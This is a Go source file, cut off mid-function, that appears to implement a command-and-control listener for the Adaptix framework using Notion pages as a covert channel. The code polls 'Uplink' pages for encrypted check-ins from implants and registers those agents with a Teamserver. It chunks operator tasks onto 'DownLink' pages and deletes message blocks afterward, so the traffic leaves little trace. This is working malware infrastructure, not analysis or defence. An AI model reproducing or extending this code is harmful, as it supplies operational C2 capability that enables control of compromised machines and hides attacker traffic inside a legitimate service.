package main

import (
	"context"
	"crypto/sha256"
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"log"
	"regexp"
	"sort"
	"strings"
	"sync"
	"time"
)

const (
	notionProtocol        = "notion"
	chunkRawSize          = 148773 // 200000 rich-text chars - 611 envelope - 1024 margin, then Base64 floor.
	maxChunks             = 512
	maxLogicalSize        = 64 * 1024 * 1024
	maxAssembliesPerAgent = 8
	maxPhysicalDedupe     = 4096
	maxLogicalDedupe      = 2048
	pollPageBudget        = 3
	pollDurationBudget    = 10 * time.Second
	chunkDelay            = 500 * time.Millisecond // matches the 2 req/s protocol budget.
	cleanupBatch          = 30
	maxAgents             = 8
	defaultPoll           = 5 * time.Second
	defaultRecvTimeout    = 180 * time.Second
	defaultHeartbeatTTL   = 5 * time.Minute
	defaultMessageTTL     = 15 * time.Minute
)

const enableNotionLog = true

func logInfo(f string, a ...any) {
	if enableNotionLog {
		log.Printf("[notion][INFO] "+f, a...)
	}
}
func logDebug(f string, a ...any) {
	if enableNotionLog {
		log.Printf("[notion][DEBUG] "+f, a...)
	}
}
func logWarn(f string, a ...any) {
	if enableNotionLog {
		log.Printf("[notion][WARN] "+f, a...)
	}
}

type TransportConfig struct {
	Protocol        string `json:"protocol"`
	ListenerName    string `json:"listener_name"` // framework-derived root title, never operator-supplied
	AccessToken     string `json:"access_token"`
	EncryptKey      string `json:"encrypt_key"` // generated internally; never requested by the UI
	PollIntervalSec int    `json:"poll_interval_sec,omitempty"`
	RecvTimeoutSec  int    `json:"recv_timeout_sec,omitempty"`
	MaxLogicalBytes int    `json:"max_logical_bytes,omitempty"`
}

func (c *TransportConfig) applyDefaults() {
	if c.PollIntervalSec <= 0 {
		c.PollIntervalSec = 5
	}
	if c.RecvTimeoutSec <= 0 {
		c.RecvTimeoutSec = 180
	}
	if c.MaxLogicalBytes <= 0 || c.MaxLogicalBytes > maxLogicalSize {
		c.MaxLogicalBytes = maxLogicalSize
	}
}
func (c TransportConfig) validateResolvedIndependent() error {
	if strings.TrimSpace(c.AccessToken) == "" {
		return errors.New("access_token is required")
	}
	if c.Protocol != "" && c.Protocol != notionProtocol {
		return errors.New("protocol must be notion")
	}
	if c.EncryptKey != "" {
		b, e := hex.DecodeString(c.EncryptKey)
		if e != nil || len(b) != 16 {
			return errors.New("internal encrypt_key must be 16 bytes hex")
		}
	}
	return nil
}
func validConfig(s string) error {
	var c TransportConfig
	if err := json.Unmarshal([]byte(s), &c); err != nil {
		return err
	}
	c.Protocol = notionProtocol
	c.applyDefaults()
	return c.validateResolvedIndependent()
}

type ResolvedTransportState struct {
	TokenPrincipalID string `json:"token_principal_id"`
	AuthorizedUserID string `json:"authorized_user_id"`
	RootPageID       string `json:"root_page_id"`
}
type PaginationCheckpoint struct {
	ParentID     string    `json:"parent_id"`
	Continuation string    `json:"continuation"`
	CollectedIDs []string  `json:"collected_ids"`
	SeenTokens   []string  `json:"seen_tokens"`
	UpdatedAt    time.Time `json:"updated_at"`
}
type ConnectionState struct {
	AgentID, AgentType, AgentPageID, UplinkPageID, DownlinkPageID string
	Generation                                                    uint32
	Active                                                        bool
	CreatedAt, LastTickAt                                         time.Time
	HighWaterSince                                                time.Time
	HandoverSent                                                  bool
	cancel                                                        context.CancelFunc
}
type chunkAssembly struct {
	Total         int
	Parts         [][]byte
	Seen          []bool
	Count         int
	ObjectIDs     []string
	CreatedAt     time.Time
	PayloadSize   int64
	PayloadSHA256 string
	Kind          string
	Generation    uint32
}
type cleanupRecord struct {
	ObjectID, AgentID, Reason string
	IsPage                    bool
	QueuedAt                  time.Time
}
type TransportNotion struct {
	Name             string
	Config           TransportConfig
	Resolved         ResolvedTransportState
	Client           *APIClient
	Active           bool
	connections      map[string]*ConnectionState
	removedAgents    map[string]bool
	recvChunks       map[string]*chunkAssembly
	checkpoints      map[string]*PaginationCheckpoint
	physicalSeen     map[string]time.Time
	logicalDelivered map[string]time.Time
	cleanupQueue     []cleanupRecord
	startedAt        time.Time
	ctx              context.Context
	cancel           context.CancelFunc
	wg               sync.WaitGroup
	mu               sync.RWMutex
	ts               Teamserver
}

type marker struct {
	V            int    `json:"v"`
	Protocol     string `json:"protocol"`
	Role         string `json:"role"`
	ListenerName string `json:"listener_name,omitempty"`
	OwnerUserID  string `json:"owner_user_id,omitempty"`
	AgentID      string `json:"agent_id,omitempty"`
	Direction    string `json:"direction,omitempty"`
	State        string `json:"state,omitempty"`
	Generation   uint32 `json:"generation"`
}
type envelope struct {
	V             int       `json:"v"`
	Protocol      string    `json:"protocol"`
	Generation    uint32    `json:"generation"`
	AgentID       string    `json:"agent_id"`
	Direction     string    `json:"direction"`
	CreatedBy     string    `json:"created_by"`
	Kind          string    `json:"kind"`
	MsgID         string    `json:"msg_id"`
	CorrelationID *string   `json:"correlation_id"`
	CreatedAt     time.Time `json:"created_at"`
	ExpiresAt     time.Time `json:"expires_at"`
	ChunkIndex    int       `json:"chunk_index"`
	ChunkTotal    int       `json:"chunk_total"`
	PayloadSize   int64     `json:"payload_size"`
	ChunkSize     int       `json:"chunk_size"`
	Encoding      string    `json:"encoding"`
	PayloadSHA256 string    `json:"payload_sha256"`
	ChunkSHA256   string    `json:"chunk_sha256"`
	Data          string    `json:"data"`
}

func newTransportNotion(name string, conf TransportConfig) *TransportNotion {
	return &TransportNotion{Name: name, Config: conf, connections: map[string]*ConnectionState{}, removedAgents: map[string]bool{}, recvChunks: map[string]*chunkAssembly{}, checkpoints: map[string]*PaginationCheckpoint{}, physicalSeen: map[string]time.Time{}, logicalDelivered: map[string]time.Time{}}
}
func (t *TransportNotion) status() string {
	if t.Active {
		return "Listen"
	}
	return "Stopped"
}

func (t *TransportNotion) Start(ts Teamserver) error {
	t.mu.Lock()
	if t.Active {
		t.mu.Unlock()
		return errors.New("listener already active")
	}
	t.Config.applyDefaults()
	if err := t.Config.validateResolvedIndependent(); err != nil {
		t.mu.Unlock()
		return err
	}
	t.ctx, t.cancel = context.WithCancel(context.Background())
	t.ts = ts
	t.Client = newAPIClient(t.Config.AccessToken, 30*time.Second)
	t.startedAt = time.Now()
	t.mu.Unlock()
	logInfo("Start listener=%s credential_len=%d", t.Name, len(t.Config.AccessToken))
	if err := t.loadDurableState(ts); err != nil {
		return err
	}
	principal, owner, err := t.Client.ResolvePATIdentity(t.ctx)
	if err != nil {
		return fmt.Errorf("resolve_pat_identity: %w", err)
	}
	t.Resolved.TokenPrincipalID, t.Resolved.AuthorizedUserID = principal, owner
	if err := t.resolveRoot(true); err != nil {
		return err
	}
	t.mu.Lock()
	t.Active = true
	t.mu.Unlock()
	t.wg.Add(1)
	go func() { defer t.wg.Done(); t.listenLoop(ts) }()
	return nil
}

func (t *TransportNotion) Stop() error {
	t.mu.Lock()
	if !t.Active {
		t.mu.Unlock()
		return nil
	}
	t.Active = false
	if t.cancel != nil {
		t.cancel()
	}
	for _, c := range t.connections {
		if c.cancel != nil {
			c.cancel()
		}
	}
	t.mu.Unlock()
	done := make(chan struct{})
	go func() { t.wg.Wait(); close(done) }()
	select {
	case <-done:
	case <-time.After(10 * time.Second):
		return errors.New("timeout waiting for notion workers")
	}
	logInfo("Stop listener=%s", t.Name)
	return nil
}

func (t *TransportNotion) loadDurableState(ts Teamserver) error {
	keys, err := ts.TsExtenderDataKeys(t.Name)
	if err != nil {
		return err
	}
	for _, k := range keys {
		switch {
		case strings.HasPrefix(k, "removed/"):
			t.removedAgents[strings.TrimPrefix(k, "removed/")] = true
		case strings.HasPrefix(k, "checkpoint/"):
			var cp PaginationCheckpoint
			if b, e := ts.TsExtenderDataLoad(t.Name, k); e == nil && json.Unmarshal(b, &cp) == nil {
				t.checkpoints[strings.TrimPrefix(k, "checkpoint/")] = &cp
			}
		case strings.HasPrefix(k, "delivered/"):
			t.logicalDelivered[strings.TrimPrefix(k, "delivered/")] = time.Now()
		case k == "resolved":
			var r ResolvedTransportState
			if b, e := ts.TsExtenderDataLoad(t.Name, k); e == nil && json.Unmarshal(b, &r) == nil {
				t.Resolved = r
			}
		}
	}
	logInfo("durable state tombstones=%d checkpoints=%d delivered=%d", len(t.removedAgents), len(t.checkpoints), len(t.logicalDelivered))
	return nil
}
func (t *TransportNotion) persist(key string, v any) error {
	b, err := json.Marshal(v)
	if err != nil {
		return err
	}
	return t.ts.TsExtenderDataSave(t.Name, key, b)
}

func (t *TransportNotion) resolveRoot(allowCreate bool) error {
	if t.Resolved.RootPageID != "" {
		if ok, _ := t.verifyRoot(t.Resolved.RootPageID); ok {
			return nil
		}
		t.Resolved.RootPageID = ""
	}
	for round := 0; round < 3; round++ {
		ids, complete, err := t.searchRootCandidates()
		if err != nil {
			return err
		}
		if !complete {
			return errors.New("root search ended incomplete")
		}
		valid := []string{}
		for _, id := range ids {
			if ok, _ := t.verifyRoot(id); ok {
				valid = append(valid, normalizeUUID(id))
			}
		}
		if len(valid) > 0 {
			sort.Strings(valid)
			t.Resolved.RootPageID = valid[0]
			_ = t.persist("resolved", t.Resolved)
			return nil
		}
		if round < 2 {
			if err := sleepContext(t.ctx, []time.Duration{2 * time.Second, 4 * time.Second}[round]); err != nil {
				return err
			}
		}
	}
	if !allowCreate {
		return errors.New("root page not found; connector is not allowed to create it")
	}
	m := marker{V: 1, Protocol: notionProtocol, Role: "root", ListenerName: t.Name, OwnerUserID: t.Resolved.AuthorizedUserID, Generation: 0, State: "active"}
	raw, _ := json.Marshal(m)
	p, err := t.Client.CreateRootPage(t.ctx, t.Name, string(raw))
	if err != nil {
		return fmt.Errorf("create_root_page: %w", err)
	}
	if ok, e := t.verifyRoot(p.ID); !ok {
		return fmt.Errorf("created root failed verification: %w", e)
	}
	t.Resolved.RootPageID = p.ID
	return t.persist("resolved", t.Resolved)
}

func (t *TransportNotion) searchRootCandidates() ([]string, bool, error) {
	cursor := ""
	seenTok := map[string]bool{}
	ids := map[string]bool{}
	for pages := 0; pages < 10000; pages++ {
		out, err := t.Client.SearchRootPage(t.ctx, t.Name, cursor)
		if err != nil {
			return nil, false, err
		}
		for _, p := range out.Results {
			if pageTitle(p) == t.Name && !p.InTrash {
				ids[p.ID] = true
			}
		}
		if out.RequestStatus != nil && out.RequestStatus.Type == "incomplete" {
			return mapKeys(ids), false, nil
		}
		if !out.HasMore && out.NextCursor == nil {
			return mapKeys(ids), true, nil
		}
		if out.NextCursor == nil || *out.NextCursor == "" || seenTok[*out.NextCursor] {
			return nil, false, errors.New("root search cursor loop/invalid termination")
		}
		seenTok[*out.NextCursor] = true
		cursor = *out.NextCursor
	}
	return nil, false, errors.New("root search page safety bound exceeded")
}

func (t *TransportNotion) verifyRoot(id string) (bool, error) {
	p, err := t.Client.RetrievePage(t.ctx, id)
	if err != nil {
		return false, err
	}
	if p.InTrash || pageTitle(p) != t.Name || fmt.Sprint(p.Parent["type"]) != "workspace" || p.Parent["workspace"] != true {
		return false, nil
	}
	blocks, err := t.collectAllChildren(id, "root-marker-"+normalizeUUID(id))
	if err != nil {
		return false, err
	}
	count := 0
	for _, b := range blocks {
		if b.Type == "paragraph" {
			var m marker
			if json.Unmarshal([]byte(blockText(b)), &m) == nil && m.V == 1 && m.Protocol == notionProtocol && m.Role == "root" && m.ListenerName == t.Name && m.OwnerUserID == t.Resolved.AuthorizedUserID && m.State == "active" {
				count++
			}
		}
	}
	return count == 1, nil
}

func (t *TransportNotion) collectAllChildren(parent, domain string) ([]notionBlock, error) {
	all := map[string]notionBlock{}
	cp := t.checkpoints[domain]
	cursor := ""
	seenTok := map[string]bool{}
	if cp != nil && cp.ParentID == parent {
		cursor = cp.Continuation
		for _, id := range cp.CollectedIDs {
			if b, e := t.Client.RetrieveBlock(t.ctx, id); e == nil {
				all[id] = b
			}
		}
		for _, x := range cp.SeenTokens {
			seenTok[x] = true
		}
	}
	for {
		started := time.Now()
		for pages := 0; pages < pollPageBudget && time.Since(started) < pollDurationBudget; pages++ {
			out, err := t.Client.ListBlockChildren(t.ctx, parent, cursor)
			if err != nil {
				if isAPIStatus(err, 400) && cursor != "" {
					cursor = ""
					seenTok = map[string]bool{}
					continue
				}
				return nil, err
			}
			for _, b := range out.Results {
				if _, ok := all[b.ID]; !ok {
					all[b.ID] = b
				}
			}
			next := ""
			if out.NextCursor != nil {
				next = *out.NextCursor
			}
			if !out.HasMore && next == "" {
				_ = t.ts.TsExtenderDataDelete(t.Name, "checkpoint/"+domain)
				delete(t.checkpoints, domain)
				return blockMapValues(all), nil
			}
			if next == "" || next == cursor || seenTok[next] {
				cursor = ""
				seenTok = map[string]bool{}
				continue
			}
			seenTok[next] = true
			cursor = next
			state := &PaginationCheckpoint{ParentID: parent, Continuation: cursor, CollectedIDs: blockMapKeys(all), SeenTokens: mapKeys(seenTok), UpdatedAt: time.Now()}
			t.checkpoints[domain] = state
			if err := t.persist("checkpoint/"+domain, state); err != nil {
				return nil, err
			}
		}
		if err := sleepContext(t.ctx, 250*time.Millisecond); err != nil {
			return nil, err
		}
	}
}

func (t *TransportNotion) listenLoop(ts Teamserver) {
	tick := time.NewTicker(time.Duration(t.Config.PollIntervalSec) * time.Second)
	clean := time.NewTicker(time.Minute)
	defer tick.Stop()
	defer clean.Stop()
	for {
		select {
		case <-t.ctx.Done():
			return
		case <-tick.C:
			if err := t.poll(ts); err != nil {
				logWarn("poll: %v", err)
			}
		case <-clean.C:
			t.cleanupExpired()
		}
	}
}
func (t *TransportNotion) poll(ts Teamserver) error {
	if err := t.scanAgents(); err != nil {
		return err
	}
	t.mu.RLock()
	agents := make([]*ConnectionState, 0, len(t.connections))
	for _, c := range t.connections {
		agents = append(agents, c)
	}
	t.mu.RUnlock()
	sort.Slice(agents, func(i, j int) bool { return agents[i].AgentID < agents[j].AgentID })
	if len(agents) > maxAgents {
		agents = agents[:maxAgents]
	}
	for _, c := range agents {
		if err := t.pollUplink(ts, c); err != nil {
			logWarn("uplink agent=%s: %v", c.AgentID, err)
		}
		if c.Active {
			if err := t.sendHostedTask(ts, c); err != nil {
				logWarn("downlink agent=%s: %v", c.AgentID, err)
			}
		}
	}
	return t.runCleanup()
}

func (t *TransportNotion) scanAgents() error {
	blocks, err := t.collectAllChildren(t.Resolved.RootPageID, "root-agents")
	if err != nil {
		return err
	}
	for _, b := range blocks {
		if b.Type != "child_page" || b.ChildPage == nil || !validAgentID(strings.ToLower(b.ChildPage.Title)) {
			continue
		}
		agentID := strings.ToLower(b.ChildPage.Title)
		if t.removedAgents[agentID] {
			continue
		}
		c, err := t.resolveAgentHierarchy(agentID, b.ID)
		if err != nil {
			continue
		}
		t.mu.Lock()
		old := t.connections[agentID]
		if old == nil || c.Generation > old.Generation {
			t.connections[agentID] = c
		}
		t.mu.Unlock()
	}
	return nil
}
func (t *TransportNotion) resolveAgentHierarchy(agentID, pageID string) (*ConnectionState, error) {
	p, err := t.Client.RetrievePage(t.ctx, pageID)
	if err != nil {
		return nil, err
	}
	if p.InTrash || pageTitle(p) != agentID || normalizeUUID(fmt.Sprint(p.Parent["page_id"])) != normalizeUUID(t.Resolved.RootPageID) {
		return nil, errors.New("agent containment mismatch")
	}
	children, err := t.collectAllChildren(pageID, "agent-"+normalizeUUID(pageID))
	if err != nil {
		return nil, err
	}
	var gen uint32
	markerOK := false
	var up, down string
	for _, b := range children {
		if b.Type == "paragraph" {
			var m marker
			if json.Unmarshal([]byte(blockText(b)), &m) == nil && m.Protocol == notionProtocol && m.Role == "agent" && m.AgentID == agentID && m.State == "active" {
				gen = m.Generation
				markerOK = true
			}
		}
		if b.Type == "child_page" && b.ChildPage != nil {
			if b.ChildPage.Title == "Uplink" {
				up = b.ID
			}
			if b.ChildPage.Title == "DownLink" {
				down = b.ID
			}
		}
	}
	if !markerOK || up == "" || down == "" {
		return nil, errors.New("incomplete agent hierarchy")
	}
	if !t.verifyDirection(up, pageID, agentID, gen, "Uplink") || !t.verifyDirection(down, pageID, agentID, gen, "DownLink") {
		return nil, errors.New("direction marker mismatch")
	}
	return &ConnectionState{AgentID: agentID, AgentPageID: pageID, UplinkPageID: up, DownlinkPageID: down, Generation: gen, CreatedAt: time.Now()}, nil
}
func (t *TransportNotion) verifyDirection(id, parent, agent string, gen uint32, direction string) bool {
	p, e := t.Client.RetrievePage(t.ctx, id)
	if e != nil || p.InTrash || pageTitle(p) != direction || normalizeUUID(fmt.Sprint(p.Parent["page_id"])) != normalizeUUID(parent) {
		return false
	}
	blocks, e := t.collectAllChildren(id, "direction-marker-"+normalizeUUID(id))
	if e != nil {
		return false
	}
	n := 0
	for _, b := range blocks {
		if b.Type == "paragraph" {
			var m marker
			if json.Unmarshal([]byte(blockText(b)), &m) == nil && m.Protocol == notionProtocol && m.Role == "direction" && m.AgentID == agent && m.Generation == gen && m.Direction == direction {
				n++
			}
		}
	}
	return n == 1
}

func (t *TransportNotion) pollUplink(ts Teamserver, c *ConnectionState) error {
	blocks, err := t.collectAllChildren(c.UplinkPageID, "uplink-"+normalizeUUID(c.UplinkPageID))
	if err != nil {
		return err
	}
	sort.Slice(blocks, func(i, j int) bool { return blocks[i].CreatedTime < blocks[j].CreatedTime })
	for _, b := range blocks {
		if b.Type != "code" || b.Code == nil || b.InTrash {
			continue
		}
		if t.physicalSeen[b.ID].After(time.Now().Add(-24 * time.Hour)) {
			continue
		}
		var e envelope
		if err := json.Unmarshal([]byte(blockText(b)), &e); err != nil {
			t.queueCleanup(b.ID, c.AgentID, "malformed", false)
			continue
		}
		if err := validateEnvelope(e, c, "agent_to_listener"); err != nil {
			t.queueCleanup(b.ID, c.AgentID, "invalid-envelope", false)
			continue
		}
		payload, complete, ids, err := t.acceptChunk(c, e, b.ID)
		if err != nil {
			t.queueCleanup(b.ID, c.AgentID, "chunk-conflict", false)
			continue
		}
		t.physicalSeen[b.ID] = time.Now()
		trimTimes(t.physicalSeen, maxPhysicalDedupe, 24*time.Hour)
		if !complete {
			continue
		}
		logical := logicalKey(e)
		if _, done := t.logicalDelivered[logical]; done {
			for _, id := range ids {
				t.queueCleanup(id, c.AgentID, "duplicate-delivered", false)
			}
			continue
		}
		if err := t.deliverUplink(ts, c, e, payload); err != nil {
			return err
		}
		t.logicalDelivered[logical] = time.Now()
		trimTimes(t.logicalDelivered, maxLogicalDedupe, 7*24*time.Hour)
		if err := t.persist("delivered/"+logical, map[string]any{"at": time.Now()}); err != nil {
			return err
		}
		for _, id := range ids {
			t.queueCleanup(id, c.AgentID, "delivery-committed", false)
		}
	}
	return nil
}

func (t *TransportNotion) acceptChunk(c *ConnectionState, e envelope, objectID string) ([]byte, bool, []string, error) {
	raw, err := base64.StdEncoding.DecodeString(e.Data)
	if err != nil {
		return nil, false, nil, err
	}
	h := sha256.Sum256(raw)
	if len(raw) != e.ChunkSize || hex.EncodeToString(h[:]) != e.ChunkSHA256 {
		return nil, false, nil, errors.New("chunk hash/size mismatch")
	}
	key := fmt.Sprintf("%s:%d:%s:%s", c.AgentID, e.Generation, e.Direction, e.MsgID)
	a := t.recvChunks[key]
	if a == nil {
		if countAssemblies(t.recvChunks, c.AgentID) >= maxAssembliesPerAgent {
			return nil, false, nil, errors.New("assembly bound reached")
		}
		a = &chunkAssembly{Total: e.ChunkTotal, Parts: make([][]byte, e.ChunkTotal), Seen: make([]bool, e.ChunkTotal), ObjectIDs: make([]string, e.ChunkTotal), CreatedAt: time.Now(), PayloadSize: e.PayloadSize, PayloadSHA256: e.PayloadSHA256, Kind: e.Kind, Generation: e.Generation}
		t.recvChunks[key] = a
	}
	if a.Total != e.ChunkTotal || a.PayloadSize != e.PayloadSize || a.PayloadSHA256 != e.PayloadSHA256 || a.Kind != e.Kind {
		return nil, false, nil, errors.New("chunk set conflict")
	}
	if a.Seen[e.ChunkIndex] {
		return nil, false, nil, nil
	}
	a.Seen[e.ChunkIndex] = true
	a.Parts[e.ChunkIndex] = raw
	a.ObjectIDs[e.ChunkIndex] = objectID
	a.Count++
	if a.Count != a.Total {
		return nil, false, nil, t.persist("assembly/"+key, a)
	}
	if a.PayloadSize < 0 || a.PayloadSize > int64(t.Config.MaxLogicalBytes) {
		delete(t.recvChunks, key)
		return nil, false, nil, errors.New("logical size exceeds bound")
	}
	buf := make([]byte, 0, a.PayloadSize)
	for _, p := range a.Parts {
		if int64(len(buf))+int64(len(p)) > int64(t.Config.MaxLogicalBytes) {
			return nil, false, nil, errors.New("assembly overflow")
		}
		buf = append(buf, p...)
	}
	ph := sha256.Sum256(buf)
	if int64(len(buf)) != a.PayloadSize || hex.EncodeToString(ph[:]) != a.PayloadSHA256 {
		return nil, false, nil, errors.New("payload hash/size mismatch")
	}
	ids := append([]string(nil), a.ObjectIDs...)
	delete(t.recvChunks, key)
	_ = t.ts.TsExtenderDataDelete(t.Name, "assembly/"+key)
	return buf, true, ids, nil
}

func (t *TransportNotion) deliverUplink(ts Teamserver, c *ConnectionState, e envelope, payload []byte) error {
	switch e.Kind {
	case "hello":
		return t.processHello(ts, c, e, payload)
	case "heartbeat":
		if len(payload) != 0 {
			return errors.New("heartbeat payload must be empty")
		}
		if err := ts.TsAgentSetTick(c.AgentID, t.Name); err != nil {
			return t.agentMissing(c.AgentID, err)
		}
		c.LastTickAt = time.Now()
		return nil
	case "result", "file", "file_control":
		if !c.Active {
			return errors.New("result before server-hello")
		}
		if err := ts.TsAgentProcessData(c.AgentID, payload); err != nil {
			return t.agentMissing(c.AgentID, err)
		}
		c.LastTickAt = time.Now()
		return nil
	default:
		return fmt.Errorf("unsupported uplink kind %q", e.Kind)
	}
}
func (t *TransportNotion) processHello(ts Teamserver, c *ConnectionState, e envelope, encryptedBeat []byte) error {
	if len(encryptedBeat) < 8 {
		return errors.New("hello beat too short")
	}
	key, err := hex.DecodeString(t.Config.EncryptKey)
	if err != nil {
		return err
	}
	plain := append([]byte(nil), encryptedBeat...)
	rc4XOR(plain, key)
	// The Adaptix beat carries the externally visible type and agent IDs as
	// four wire-order bytes. Preserve that byte order so the hierarchy marker,
	// envelope, and Teamserver identifier all refer to the same agent.
	agentType := hex.EncodeToString(plain[0:4])
	agentID := hex.EncodeToString(plain[4:8])
	if agentID != c.AgentID {
		return errors.New("marker/envelope/decrypted beat agent_id mismatch")
	}
	if t.removedAgents[agentID] {
		return errors.New("removed-agent tombstone")
	}
	if !ts.TsAgentIsExists(agentID) {
		if _, err := ts.TsAgentCreate(agentType, agentID, plain[8:], t.Name, "notion", true); err != nil {
			return err
		}
	}
	corr := e.MsgID
	if err := t.sendLogical(c, "server_hello", &corr, nil); err != nil {
		return err
	}
	c.AgentType = agentType
	c.Active = true
	c.LastTickAt = time.Now()
	return ts.TsAgentSetTick(agentID, t.Name)
}

func (t *TransportNotion) sendHostedTask(ts Teamserver, c *ConnectionState) error {
	children, err := t.collectAllChildren(c.DownlinkPageID, "downlink-watermark-"+normalizeUUID(c.DownlinkPageID))
	if err != nil {
		return err
	}
	blocks := 0
	for _, b := range children {
		if b.Type == "code" && !b.InTrash {
			blocks++
		}
	}
	if blocks >= 400 {
		if c.HighWaterSince.IsZero() {
			c.HighWaterSince = time.Now()
		}
		if !c.HandoverSent && blocks < 512 && (blocks >= 511 || time.Since(c.HighWaterSince) >= 5*time.Minute) {
			if err := t.sendLogical(c, "handover", nil, nil); err != nil {
				return err
			}
			c.HandoverSent = true
		}
		return nil
	}
	if blocks <= 100 {
		c.HighWaterSince = time.Time{}
	}
	data, err := ts.TsAgentGetHostedAll(c.AgentID, t.Config.MaxLogicalBytes)
	if err != nil {
		return t.agentMissing(c.AgentID, err)
	}
	if len(data) == 0 {
		return nil
	}
	return t.sendLogical(c, "task", nil, data)
}
func (t *TransportNotion) sendLogical(c *ConnectionState, kind string, corr *string, data []byte) error {
	if len(data) > t.Config.MaxLogicalBytes {
		return errors.New("logical payload exceeds configured 64MiB cap")
	}
	total := (len(data) + chunkRawSize - 1) / chunkRawSize
	if total == 0 {
		total = 1
	}
	if total > maxChunks {
		return errors.New("chunk_total exceeds 512")
	}
	msg := newMessageID()
	full := sha256.Sum256(data)
	intent := map[string]any{"agent_id": c.AgentID, "generation": c.Generation, "kind": kind, "msg_id": msg, "size": len(data), "created_at": time.Now()}
	if err := t.persist("outbox/"+msg, intent); err != nil {
		return err
	}
	for i := 0; i < total; i++ {
		start := i * chunkRawSize
		end := start + chunkRawSize
		if end > len(data) {
			end = len(data)
		}
		var part []byte
		if start < len(data) {
			part = data[start:end]
		}
		ch := sha256.Sum256(part)
		e := envelope{V: 1, Protocol: notionProtocol, Generation: c.Generation, AgentID: c.AgentID, Direction: "listener_to_agent", CreatedBy: "listener", Kind: kind, MsgID: msg, CorrelationID: corr, CreatedAt: time.Now().UTC(), ExpiresAt: time.Now().Add(defaultMessageTTL).UTC(), ChunkIndex: i, ChunkTotal: total, PayloadSize: int64(len(data)), ChunkSize: len(part), Encoding: "base64", PayloadSHA256: hex.EncodeToString(full[:]), ChunkSHA256: hex.EncodeToString(ch[:]), Data: base64.StdEncoding.EncodeToString(part)}
		raw, _ := json.Marshal(e)
		if len(raw) > maxRichTextSegment*maxRichTextItems {
			return errors.New("serialized envelope exceeds Notion Code Block capacity")
		}
		id, err := t.Client.AppendEnvelope(t.ctx, c.DownlinkPageID, string(raw))
		if err != nil {
			if found, _ := t.findEnvelope(c.DownlinkPageID, msg, i); found {
				return nil
			}
			return err
		}
		logInfo("task append agent=%s kind=%s msg=%s chunk=%d/%d object=%s", c.AgentID, kind, msg, i+1, total, id)
		if i+1 < total {
			if err := sleepContext(t.ctx, chunkDelay); err != nil {
				return err
			}
		}
	}
	return nil
}
func (t *TransportNotion) findEnvelope(parent, msg string, seq int) (bool, error) {
	blocks, err := t.collectAllChildren(parent, "redetect-"+normalizeUUID(parent))
	if err != nil {
		return false, err
	}
	for _, b := range blocks {
		if b.Type == "code" {
			var e envelope
			if json.Unmarshal([]byte(blockText(b)), &e) == nil && e.MsgID == msg && e.ChunkIndex == seq {
				return true, nil
			}
		}
	}
	return false, nil
}

func (t *TransportNotion) queueCleanup(id, agent, reason string, isPage bool) {
	t.cleanupQueue = append(t.cleanupQueue, cleanupRecord{ObjectID: id, AgentID: agent, Reason: reason, IsPage: isPage, QueuedAt: time.Now()})
	_ = t.persist("cleanup/"+normalizeUUID(id), t.cleanupQueue[len(t.cleanupQueue)-1])
}
func (t *TransportNotion) runCleanup() error {
	n := cleanupBatch
	if len(t.cleanupQueue) < n {
		n = len(t.cleanupQueue)
	}
	keep := t.cleanupQueue[:0]
	for i, r := range t.cleanupQueue {
		if i >= n {
			keep = append(keep, r)
			continue
		}
		var err error
		if r.IsPage {
			err = t.Client.TrashPage(t.ctx, r.ObjectID)
		} else {
			err = t.Client.DeleteBlock(t.ctx, r.ObjectID)
		}
		if err != nil && !isAPIStatus(err, 404) {
			keep = append(keep, r)
			continue
		}
		_ = t.ts.TsExtenderDataDelete(t.Name, "cleanup/"+normalizeUUID(r.ObjectID))
		logDebug("cleanup object=%s agent=%s reason=%s", r.ObjectID, r.AgentID, r.Reason)
	}
	t.cleanupQueue = keep
	return nil
}
func (t *TransportNotion) cleanupExpired() {
	now := time.Now()
	for k, a := range t.recvChunks {
		if now.Sub(a.CreatedAt) > defaultMessageTTL {
			for _, id := range a.ObjectIDs {
				if id != "" {
					t.queueCleanup(id, "", "orphan-chunk", false)
				}
			}
			delete(t.recvChunks, k)
			_ = t.ts.TsExtenderDataDelete(t.Name, "assembly/"+k)
		}
	}
	trimTimes(t.physicalSeen, maxPhysicalDedupe, 24*time.Hour)
	trimTimes(t.logicalDelivered, maxLogicalDedupe, 7*24*time.Hour)
}

func (t *TransportNotion) removeAgent(ts Teamserver, agentID string) error {
	if err := t.markRemovedAgent(ts, agentID); err != nil {
		return err
	}
	t.mu.Lock()
	delete(t.connections, agentID)
	t.mu.Unlock()
	return t.cleanupAgent(agentID)
}
func (t *TransportNotion) markRemovedAgent(ts Teamserver, agentID string) error {
	t.removedAgents[agentID] = true
	return ts.TsExtenderDataSave(t.Name, "removed/"+agentID, []byte(time.Now().UTC().Format(time.RFC3339Nano)))
}
func (t *TransportNotion) agentMissing(agentID string, cause error) error {
	_ = t.markRemovedAgent(t.ts, agentID)
	_ = t.cleanupAgent(agentID)
	return cause
}
func (t *TransportNotion) cleanupAgent(agentID string) error {
	blocks, err := t.collectAllChildren(t.Resolved.RootPageID, "cleanup-root-"+agentID)
	if err != nil {
		return err
	}
	for _, b := range blocks {
		if b.Type != "child_page" || b.ChildPage == nil || strings.ToLower(b.ChildPage.Title) != agentID {
			continue
		}
		c, e := t.resolveAgentHierarchy(agentID, b.ID)
		if e != nil {
			continue
		}
		for _, dir := range []string{c.UplinkPageID, c.DownlinkPageID} {
			entries, e := t.collectAllChildren(dir, "cleanup-dir-"+normalizeUUID(dir))
			if e != nil {
				return e
			}
			for _, x := range entries {
				if x.Type == "paragraph" {
					continue
				}
				if x.Type != "code" {
					return errors.New("strict cleanup stopped: non-protocol child")
				}
				t.queueCleanup(x.ID, agentID, "agent-remove", false)
			}
			t.queueCleanup(dir, agentID, "agent-remove-direction", true)
		}
		t.queueCleanup(c.AgentPageID, agentID, "agent-remove-session", true)
	}
	return t.runCleanup()
}

func validateEnvelope(e envelope, c *ConnectionState, direction string) error {
	if e.V != 1 || e.Protocol != notionProtocol || e.AgentID != c.AgentID || e.Generation != c.Generation || e.Direction != direction || e.CreatedBy != "agent" || e.Encoding != "base64" {
		return errors.New("identity/routing mismatch")
	}
	if e.MsgID == "" || e.ChunkTotal < 1 || e.ChunkTotal > maxChunks || e.ChunkIndex < 0 || e.ChunkIndex >= e.ChunkTotal || e.ChunkSize < 0 || e.ChunkSize > chunkRawSize || e.PayloadSize < 0 || e.PayloadSize > maxLogicalSize {
		return errors.New("envelope bounds")
	}
